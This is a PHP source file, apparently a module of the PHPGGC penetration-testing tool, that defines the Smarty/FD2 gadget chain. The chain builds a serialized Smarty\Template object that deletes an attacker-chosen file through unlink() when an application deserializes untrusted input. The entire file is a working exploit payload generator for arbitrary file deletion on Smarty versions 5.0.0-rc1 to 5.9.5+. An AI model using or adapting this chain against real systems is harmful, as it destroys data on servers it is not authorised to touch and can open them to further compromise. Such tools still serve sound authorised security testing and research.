<?php

namespace GadgetChain\Smarty;

class FD2 extends \PHPGGC\GadgetChain\FileDelete
{
    public static $version = '5.0.0-rc1 <= 5.9.5+';
    public static $vector = '__destruct';
    public static $author = 'quirmz';
    public static $information = 'Updated version of Smarty/FD/1 that deletes a file via \'unlink()\'.';
    public static $parameters = [
        'remote_path'
    ];

    public function generate(array $parameters)
    {
        return new \Smarty\Template($parameters['remote_path']);
    }
}

?>
